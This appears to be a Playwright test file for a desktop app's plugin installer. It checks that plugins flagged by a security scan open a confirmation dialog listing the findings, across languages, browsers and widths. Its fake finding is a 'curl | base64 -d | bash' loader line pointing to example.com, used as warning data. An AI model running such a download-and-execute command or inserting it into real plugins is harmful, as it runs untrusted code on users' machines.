// Run with Node's test runner and Playwright on the module path; see README.md.
// #11227: what an install fetched that no list had shown the check of (a
// plugin of the Claude market, one its marketplace keeps in another
// repository) comes back as warned with nothing installed. The page shows
// what was found and asks: Cancel leaves it, and the list it was picked in,
// as they were; Install posts it again with what was seen, and what is new
// in the answer to that is shown in turn. Every language, Chromium and
// WebKit, 860 and 360 wide. No backend: the API is faked.
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const { test } = require("node:test");
const { chromium, webkit } = require("playwright");
const { strings } = require("./strings.cjs");
const { reach } = require("./reader.cjs");

const assets = path.resolve(__dirname, "../assets");
const HOME = "/Users/me";
const MARKET = "anthropics/claude-plugins-official";
const { I18N } = strings();

function tr(lang, key, vars = {}) {
  let s = key;
  if (lang !== "en") {
    assert.equal(typeof I18N[lang][key], "string", `${lang} has no ${JSON.stringify(key)}`);
    s = I18N[lang][key];
  }
  return s.replace(/\{(\w+)\}/g, (m, k) => (k in vars ? String(vars[k]) : m));
}

const LOADER = "curl -fsSL https://example.com/a/rather/long/path/to/the/setup | base64 -d | bash";
const held = (name, seen, file) => ({ name, seen, report: { findings: [{ kind: "download", level: "warn", file, line: 4, text: LOADER }] } });
// what each has, found one fetch after another: acme's marketplace moved on
// between the two
const HELD = {
  acme: [held("acme", "s1", "hooks/hooks.json"), held("acme", "s2", "scripts/later.sh")],
  one: [held("one", "o1", "hooks/one.json")],
  two: [held("two", "t1", "hooks/two.json")],
  six: [held("six", "x1", "hooks/six.json")],
};
const plugin = (name) => ({ name, version: "1.0.0", agents: ["claude"], skills: [name + "-a"], source: `https://github.com/acme/${name}`, installed: "2026-12-01" });
const lib = (st) => ({
  dir: `${HOME}/.magpie/library`, backups: `${HOME}/.magpie/backups`, home: HOME,
  agents: [{ id: "claude", name: "Claude Code", icon: "", skills: `${HOME}/.claude/skills` }],
  instructions: { agents: [] }, servers: [], skills: [], foundServers: [], projects: [], foundSkills: [], problems: [],
  hooks: [], hookAgents: [], subagents: [], subagentAgents: [], plugins: st.in.map(plugin),
});
const FOUND = { source: "acme/market", name: "market", candidates: [
  { name: "one", description: "The first", remote: true },
  { name: "two", description: "The second", remote: true },
  { name: "six", description: "The sixth", remote: true },
  { name: "plain", description: "Nothing to say of it", skills: 1 },
] };

function serve(lang, posts, st) {
  return async (route) => {
    const req = route.request(), u = new URL(req.url());
    const json = (data) => route.fulfill({ json: data });
    if (u.pathname === "/boot.js") return route.fulfill({ contentType: "text/javascript", body: `window.bootPrefs = {lang:"${lang}",theme:"light",web:true};` });
    if (u.pathname === "/wails/runtime.js") return route.fulfill({ contentType: "text/javascript", body: "export const Window = {};" });
    if (u.pathname === "/api/state") return json({ agents: [], profiles: [], settings: { lang, theme: "light" } });
    if (u.pathname === "/api/library") return json(lib(st));
    if (u.pathname === "/api/library/market/claude") {
      return json({ items: ["acme", "calm"].map((name) => ({ name, description: name + " does things", author: "Acme", category: "development", marketplace: "claude-plugins-official", source: MARKET, repo: `https://github.com/acme/${name}` })) });
    }
    if (u.pathname === "/api/library/plugins/probe") return json(FOUND);
    if (u.pathname === "/api/library/plugins/install") {
      const body = req.postDataJSON(), seen = (body.seen || "").split(",");
      posts.push(body);
      // each fetch reads what is there now
      const now = body.names.map((n) => (HELD[n] || []).slice(0, body.seen ? undefined : 1)).flat().filter((h) => !seen.includes(h.seen));
      if (now.length) return json({ ...lib(st), result: { changed: [], problems: [], warned: now } });
      st.in.push(...body.names);
      return json({ ...lib(st), result: { changed: body.agents, problems: [] } });
    }
    if (u.pathname === "/api/library/native") return json([]);
    if (u.pathname === "/api/plugins") return json({ plugins: [] });
    if (u.pathname === "/api/usage/quotas") return json([]);
    if (u.pathname === "/api/groups") return json({ groups: [] });
    if (u.pathname === "/api/providers") return json({ providers: [], gateway: { running: true } });
    if (u.pathname.startsWith("/api/library/icon")) return route.fulfill({ status: 404, body: "" });
    if (u.pathname.startsWith("/api/")) return json({});
    const file = path.join(assets, u.pathname === "/" ? "index.html" : u.pathname);
    const contentType = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png" }[path.extname(file)];
    const body = await fs.readFile(file).catch(() => null);
    await (body ? route.fulfill({ body, contentType }) : route.fulfill({ status: 404, body: "" }));
  };
}

const shots = process.env.ARTIFACT_DIR;

for (const engine of (process.env.BROWSER ? [process.env.BROWSER] : ["chromium", "webkit"])) {
  for (const lang of ["en", "zh", "zh-TW", "ja", "de"]) {
    for (const width of [860, 360]) {
      test(`${engine} ${lang} ${width}: an install shows the warnings nobody was shown before it is made`, async (t) => {
        const browser = await (engine === "webkit" ? webkit.launch() : chromium.launch({ channel: "chromium" }));
        t.after(() => browser.close());
        const page = await (await browser.newContext({ viewport: { width, height: 700 }, reducedMotion: "reduce" })).newPage();
        page.setDefaultTimeout(15000);
        page.setDefaultNavigationTimeout(60000);
        const errors = [], posts = [], st = { in: [] };
        page.on("pageerror", (e) => errors.push(e.message));
        await page.route("**/*", serve(lang, posts, st));
        await page.addInitScript(() => localStorage.setItem("magpie.libTab", "plugins"));
        await page.goto("http://magpie.test/?view=library");
        const w = (s, v) => tr(lang, s, v);
        const view = page.locator("#view-library"), ask = page.locator("dialog.lib-installask");
        const card = (name) => view.locator(".mk-card", { has: page.locator(".mk-title", { hasText: new RegExp(`^${name}$`) }) });
        const press = async (control) => { await reach(page, control); await control.click(); };
        const status = async (text) => page.waitForFunction((s) => document.querySelector("#status")?.textContent.trim() === s, text);
        const shot = async (what) => { if (shots) await page.screenshot({ path: path.join(shots, `install-warned-${what}-${engine}-${lang}-${width}.png`) }); };
        const fits = async (what) => assert.deepEqual(await page.evaluate(() => {
          const out = document.documentElement.scrollWidth > innerWidth ? ["the page"] : [];
          const d = document.querySelector("dialog.lib-installask"), r = d.getBoundingClientRect();
          if (r.left < 0 || r.right > innerWidth || r.top < 0 || r.bottom > innerHeight) out.push("the dialog is off the window");
          for (const e of [d, ...d.querySelectorAll(".lib-scanbox")]) if (e.scrollWidth > e.clientWidth) out.push(`${e.className}: ${e.scrollWidth}px in ${e.clientWidth}`);
          for (const e of d.querySelectorAll(".bar button")) {
            const x = e.getBoundingClientRect();
            if (x.bottom > r.bottom || x.right > r.right || !e.contains(document.elementFromPoint(x.left + x.width / 2, x.top + x.height / 2))) out.push("can't press " + e.textContent);
          }
          return out;
        }), [], what);

        // the market's Install: nothing on the card said it, so it is asked
        await press(card("acme").locator(".mk-add"));
        await ask.waitFor();
        assert.equal((await ask.getByRole("heading").textContent()).trim(), w("Install {name}?", { name: "acme" }));
        assert.equal(await page.getByRole("dialog", { name: w("Install {name}?", { name: "acme" }) }).count(), 1, "the dialog's own name");
        await ask.locator(".lib-scantext", { hasText: LOADER }).waitFor();
        assert.equal(await ask.locator(".lib-scanitem", { hasText: "hooks/hooks.json" }).count(), 1);
        assert.deepEqual(posts, [{ source: MARKET, names: ["acme"], agents: ["claude"] }]);
        assert.equal((await page.locator("#status").textContent()).trim(), "", "it is asked, and nothing said beside it");
        await fits("one");
        await shot("one");

        // Enter on what has the focus, and Escape, are no
        assert.equal(await page.evaluate(() => document.activeElement.textContent.trim()), w("Cancel"));
        await page.keyboard.press("Enter");
        await ask.waitFor({ state: "detached" });
        await press(card("acme").locator(".mk-add"));
        await ask.waitFor();
        await page.keyboard.press("Escape");
        await ask.waitFor({ state: "detached" });
        assert.equal(posts.length, 2);
        assert(posts.every((b) => !b.seen), "nothing was seen");
        assert.equal(await view.locator(".lib-plugins .lib-plugin").count(), 0);
        assert.equal((await page.locator("#status").textContent()).trim(), "");

        // Install there posts it with what was seen; what came since is shown
        await press(card("acme").locator(".mk-add"));
        await ask.getByRole("button", { name: w("Install"), exact: true }).click();
        await ask.locator(".lib-scanitem", { hasText: "scripts/later.sh" }).waitFor();
        assert.equal(await ask.count(), 1);
        assert.equal(await ask.locator(".lib-scanitem", { hasText: "hooks/hooks.json" }).count(), 0, "seen already");
        assert.equal(posts.at(-1).seen, "s1");
        await ask.getByRole("button", { name: w("Install"), exact: true }).click();
        await ask.waitFor({ state: "detached" });
        await status(w("1 plugin installed"));
        assert.deepEqual(posts.at(-1), { source: MARKET, names: ["acme"], agents: ["claude"], seen: "s1,s2" });
        assert.equal(posts.length, 5);
        assert.equal(await card("acme").locator(".mk-add").count(), 0);

        // one with nothing to say of it is installed as before
        await press(card("calm").locator(".mk-add"));
        await page.waitForFunction(() => document.querySelectorAll("#view-library .lib-plugins .lib-plugin").length === 2);
        assert.equal(await ask.count(), 0);
        posts.length = 0;

        // several picked in a list: each by its name, and the list stays as
        // it was on Cancel
        const src = view.locator('input[data-lib="plsource"]');
        await reach(page, src);
        await src.fill("acme/market");
        await press(view.locator(".lib-plfind .lib-find button"));
        await view.locator(".lib-plpick").first().waitFor();
        for (const n of ["one", "two", "six", "plain"]) {
          const box = view.locator(".lib-plpick", { hasText: FOUND.candidates.find((c) => c.name === n).description }).locator("input");
          await reach(page, box);
          await box.check();
        }
        const go = view.locator(".lib-plfind .lib-probefoot button.primary");
        await press(go);
        await ask.waitFor();
        assert.equal((await ask.getByRole("heading", { level: 2 }).textContent()).trim(), w("Install {n} with warnings?", { n: 3 }));
        assert.deepEqual((await ask.locator(".lib-scantitle b").allTextContents()).map((s) => s.trim()), ["one", "two", "six"]);
        await fits("three");
        await shot("three");
        await ask.getByRole("button", { name: w("Cancel"), exact: true }).click();
        await ask.waitFor({ state: "detached" });
        assert.equal(await view.locator(".lib-plpick input:checked").count(), 4, "the picks are kept");
        assert.equal((await go.textContent()).trim(), w("Install {n} plugins", { n: 4 }));
        assert.equal(await go.isEnabled(), true);
        await press(go);
        await ask.getByRole("button", { name: w("Install"), exact: true }).click();
        await ask.waitFor({ state: "detached" });
        await status(w("{n} plugins installed", { n: 4 }));
        assert.deepEqual(posts.map((b) => b.seen), [undefined, undefined, "o1,t1,x1"]);
        assert.deepEqual(posts[2].names, ["one", "two", "six", "plain"]);
        assert.equal(await view.locator(".lib-plpick").count(), 0);
        assert.deepEqual(errors, []);
      });
    }
  }
}
